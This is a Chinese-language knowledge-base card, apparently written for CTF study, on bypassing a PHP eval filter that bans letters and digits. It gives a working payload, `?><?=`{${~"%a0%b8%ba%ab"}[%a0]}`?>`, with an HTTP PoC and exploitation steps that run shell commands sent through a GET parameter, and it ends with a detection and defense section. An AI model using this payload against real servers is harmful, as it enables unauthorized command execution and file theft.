---
id: web-php-rce-no-alnum-backtick-tilde-get-interpolation
title: 无字母数字 eval 反引号内取反插值构造 $_GET：任意 GET 参数当 shell 命令执行
type: scenario
domain: web
path: web/php/rce
technique: php-no-alnum-backtick-tilde-interpolation-get-command
tags:
- php
- rce
- eval
- no-alnum
- bitwise-not
- backtick
- variable-variable
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V981
  verified_at: '2026-11-20T23:34:17+08:00'
  notes: 已对照原文核对：反引号内取反插值构造 $_GET 的 payload 与原文一致；本地 PHP 7.3.4 用无害值验证插值语义通过，PHP 8.2 因下标裸高字节抛 undefined constant Error，已把卡内 PHP 版本触发条件修正为 5.4-7.x；未对真实目标验证。
url: /docs/web/php/rce/web-php-rce-no-alnum-backtick-tilde-get-interpolation/
draft: false
kb_aliases:
- ${~"%a0%b8%ba%ab"}[%a0]
- 反引号取反构造 $_GET
- 无字母数字反引号 RCE
- 高字节取反插值
- ?><?=`{${~...}[...]}`?>
---

## 一句话结论

当 `eval($_GET['shell'])` 前只做 `/[a-z0-9]/i` 这类字母数字黑名单、却放行 `$ { } [ ] " ~ . ? > < = ;` 与反引号时，提交 `?><?=`{${~"%a0%b8%ba%ab"}[%a0]}`?>`：URL 解码后的四个高字节 0xA0/0xB8/0xBA/0xAB 取反正好得到 `_GET`，插值得到 `$_GET[0xA0]` 的值，反引号把它交给 shell 执行；命令通过名为 `%a0` 的 GET 参数传入，整个 payload 解码后不含任何 ASCII 字母数字。

## 原理

- **URL 解码先于过滤**：PHP 在填充 `$_GET` 时把查询串中的 `%a0` 等百分号转义解码为原始字节。payload 里写 `%a0%b8%ba%ab`，eval 收到的值是四个字节 0xA0、0xB8、0xBA、0xAB，而不是 12 个可打印字符。
- **按位取反得到关键字**：PHP 的 `~` 对字符串逐字节取反，0xA0→0x5F（`_`）、0xB8→0x47（`G`）、0xBA→0x45（`E`）、0xAB→0x54（`T`），所以 `~"\xA0\xB8\xBA\xAB"` 恰好是 `_GET`。
- **字符串内的可变变量插值**：`${expr}` 在双引号/反引号字符串中把 expr 求值结果当作变量名使用；`{${expr}[key]}` 进一步把下标作用在该可变变量上，于是 `${~"\xA0\xB8\xBA\xAB"}[0xA0]` 等价于 `$_GET[0xA0]`，取到攻击者以 `%a0` 为参数名提交的字符串（PHP 7.3 CLI 语义验证通过：`{${~"...bytes..."}[...]}` 能取到 `$_GET` 对应键的值）。
- **反引号执行并回显**：反引号字符串先按双引号规则做变量插值，再把结果交给 shell（等价 `shell_exec`）；外层 `?>` 退出 PHP 模式，`<?=` 把反引号命令的输出 echo 回响应，因此有直接回显。
- **为什么能过过滤**：正则作用于解码后的参数值，解码后只剩高字节和符号，没有 `[a-z0-9]`；`%a0` 这样的可打印形式只存在于原始 query 中。
- **边界**：若 PHP 前面存在第二次 URL 解码、或代理/WAF 把高字节重新编码，取反结果不再是 `_GET`；`disable_functions` 禁用 `shell_exec` 时反引号同样不可用（反引号编译为 shell_exec）；`%a0` 作为参数名被过滤时，可换其他字节组合或异或对构造 `_GET` 与键名。

## 触发条件

- 存在 `eval($_GET[...])`/`eval($_POST[...])` 等代码执行入口。
- 过滤是“禁止字母数字”的黑名单（如 `preg_match('/[a-z0-9]/is', ...)`），未禁 `~ . { } [ ] " $ _ = ; ? > <` 与反引号。
- PHP 5.4–7.x 可用（`<?=` 从 5.4 起始终可用）；下标里的裸高字节在 PHP 7 下作为未定义常量触发 warning（若错误处理器把 warning 转异常则失效），PHP 8.0+ 抛 Error 不可用；`${...}` 字符串插值在 PHP 8.2 起弃用。
- Web 侧不对参数做二次解码；GET 参数名允许非 ASCII 原始字节（PHP 默认允许）。
- `disable_functions` 未禁用 `shell_exec`/反引号。

## 利用步骤

1. 通过源码泄露或报错确认入口 `eval($_GET['shell'])` 与过滤正则，确认反引号未被 `disable_functions` 禁用。
2. 发送 `shell=?><?=`{${~"%a0%b8%ba%ab"}[%a0]}`?>`，同时以 `%a0` 为参数名传入命令，例如 `%a0=id`。
3. 响应中出现命令输出；换成 `cat /flag`、`ls /` 等继续读取。
4. 若 `%a0` 键被限制，可换其他高字节组合构造 `_GET`/`_POST`（按目标字母逐字节取反选字节），并相应更换参数名。

## PoC

原始请求（payload 与参数名里的 `%a0` 必须只被解码一次，不能写成 `%25a0`）：

```http
GET /?shell=?><?=`{${~"%a0%b8%ba%ab"}[%a0]}`?>`&%a0=cat%20/flag HTTP/1.1
Host: target
```

- `~"%a0%b8%ba%ab"` 解码为四字节后取反 = `_GET`。
- `${...}[%a0]` 解码后按 0xA0 下标取 `$_GET`，拿到 `cat /flag`。
- 反引号执行该命令，`<?=` 输出结果。

## 变体与关联

- **取反 vs 异或**：本卡只用单个操作数 `~`；若 `~` 被禁，可用两串等长字符串异或生成 `_GET`（参见 [[web-php-rce-no-alnum-xor-encoded-string-construction]]）。
- **与上传临时文件 glob 的区别**：`?><?=` . /???/????????[@-[]`?>` 依赖文件上传与 /tmp 命名（[[web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload]]）；本卡不依赖上传，命令经 GET 参数回显，触发条件更少，但要求 `~`、`{ }` 与反引号可用。
- **无回显场景**：若 `<?=` 被过滤，可只保留反引号执行，通过重定向写文件或 DNS/HTTP 外带取结果。

## 检测与防御

- 不要对用户输入使用 `eval`；若必须，改为固定模板 + 严格白名单（只允许预定义表达式）。
- WAF 在 URL 解码后再匹配，并检查高字节/不可打印字节；对 `~` + 字符串字面量、`${`、反引号与 `?>`/`<?=` 的组合告警。
- `disable_functions` 禁用 `shell_exec`（同时使反引号失效）、`exec`、`system` 等；设置 `open_basedir`。
- 审计日志中对含非 UTF-8 高字节的查询参数、以及短 payload 中出现反引号/短标签的请求重点关注。
